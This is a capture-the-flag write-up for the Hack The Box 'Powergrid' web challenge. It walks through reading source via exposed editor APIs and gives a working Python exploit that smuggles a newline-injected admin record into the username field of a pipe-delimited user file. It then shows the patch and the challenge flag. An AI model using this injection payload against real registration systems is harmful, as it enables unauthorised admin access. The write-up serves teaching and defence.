# HTB — Powergrid

## Challenge Information

- Category: Web / GamePwn
- Difficulty: Easy
- Target: `154.57.x.x:xxxxx`

## Objective

The Powergrid application contains an operator registration and login system. The goal is to obtain administrator access, identify the vulnerability, patch the vulnerable application code, restart the service, and verify the fix.

## Initial reconnaissance

The target serves a web application, so I checked the root page first:

```bash
curl -i http://154.57.x.x:xxxxx/
```

The response showed an application called `HTB Editor`. This was an important clue because the challenge was not only a normal login page; it also provided a browser-based source editor.

I downloaded the JavaScript bundle referenced by the page:

```bash
curl -s \
  http://154.57.x.x:xxxxx/assets/index-Ck7fU8KD.js \
  -o powergrid.js
```

I then searched the bundle for API endpoints and functionality:

```bash
rg -o '/api[^" ]+|WebSocket|socket|verify|restart|directory|create-file' powergrid.js
```

This revealed useful editor APIs, including:

```text
/api/directory
/api/file
/api/create-file
/api/restart
/api/verify
/socket.io
```

## Discovering the source files

The directory endpoint returned the project file tree:

```bash
curl -s http://154.57.x.x:xxxxx/api/directory
```

The interesting files were:

```text
exploit/solver.py
index.js
routes/auth.js
routes/views.js
utils/db.js
users.txt
```

The source files could be read with the file endpoint:

```bash
curl -sG http://154.57.x.x:xxxxx/api/file \
     --data-urlencode path=exploit/solver.py
```

I repeated this for the authentication and database files:

```bash
curl -sG http://154.57.x.x:xxxxx/api/file \
     --data-urlencode path=routes/auth.js

curl -sG http://154.57.x.x:xxxxx/api/file \
     --data-urlencode path=utils/db.js
```

## Vulnerable registration logic

The registration route calls `addUser()` with the username supplied by the user:

```js
const success = addUser(username, password, 'operator');
```

The database helper stores users in a pipe-separated text file:

```js
const data = users.map(user =>
    `${user.username}|${user.password}|${user.role}`
).join('\n');
```

The username was not sanitized before being written to the file. This allowed newline and pipe characters to inject additional records.

The parser later interpreted each injected line as a separate user record:

```js
const parts = line.split('|');
const [username, password, role] = parts;
```

This created a CRLF injection vulnerability that could be used to insert an administrator account.

## Privilege escalation payload

The vulnerable registration format was:

```text
randomuser|4befd7f713861d52cb520dcf4b5b262b11a306fbd19a76563fa36b07e99a7aef|admin
randomuser
```

The first line creates an administrator record. The second line is the original username that is used for authentication.

The password hash corresponds to:

```text
CoolPassword17!
```

The exploit can be performed with Python:

```python
import random
import string
import requests

BASE_URL = "http://154.57.x.x:xxxxx"
username = "".join(random.choices(string.ascii_lowercase, k=8))
password = "CoolPassword17!"

payload = (
    f"{username}|"
    "4befd7f713861d52cb520dcf4b5b262b11a306fbd19a76563fa36b07e99a7aef"
    "|admin\n"
    f"{username}"
)

session = requests.Session()

response = session.post(
    f"{BASE_URL}/challenge/api/auth/register",
    json={"username": payload, "password": password},
)
print(response.text)

response = session.post(
    f"{BASE_URL}/challenge/api/auth/login",
    json={"username": username, "password": password},
)
print(response.text)

response = session.get(f"{BASE_URL}/challenge/dashboard")
print(response.status_code)
print("admin" in response.text.lower())
```

The login response confirmed that the role was `admin`, and `/challenge/dashboard` returned the administrator control panel.

## Patching the vulnerability

The correct fix is to reject delimiters that can break the user-file format. I patched `utils/db.js` before constructing the user object:

```js
// Reject delimiters that could inject additional user records or roles.
if (/[|\r\n]/.test(username)) {
    return false;
}

// Add new user
const newUser = {
    username,
    password: hashPassword(password),
    role
};
```

This prevents a username from adding new fields or new lines to `users.txt`.

## Saving the patch through WebSocket

The editor uses Socket.IO to save files. The relevant connection is:

```text
/socket.io/?EIO=4&transport=websocket
```

The save event has this structure:

```json
[
  "message",
  {
    "type": "save",
    "data": {
      "fileName": "utils/db.js",
      "content": "...patched source...",
      "md5": "current-server-md5"
    }
  }
]
```

The server uses the current file hash for conflict detection. When an incorrect hash is supplied, it returns a `save_conflict` message. Supplying the current hash allows the patched file to be saved and returns `save_success`.

## Restarting and verifying

After saving the patch, the service must be restarted so the updated source is loaded:

```bash
curl -b cookies.txt -c cookies.txt \
     -X POST http://154.57.x.x:xxxxx/api/restart
```

The final verification endpoint is:

```bash
curl -b cookies.txt \
     http://154.57.x.x:xxxxx/api/verify
```

The endpoint returned the flag after the vulnerability was successfully patched.

## Flag

```text
HTB{l3g4cy_db_w1th_crlf_2_pr1v_3sc4l4t10n}
```

## Lessons learned

- Never store user-controlled fields in a delimiter-based file without strict validation.
- Newline injection can create additional records in a line-oriented database.
- Role values must never be controlled indirectly through an untrusted field.
- Admin access was required to edit the application and verify the patch.
- The editor's WebSocket save protocol included an MD5 conflict check that had to be satisfied before saving changes.
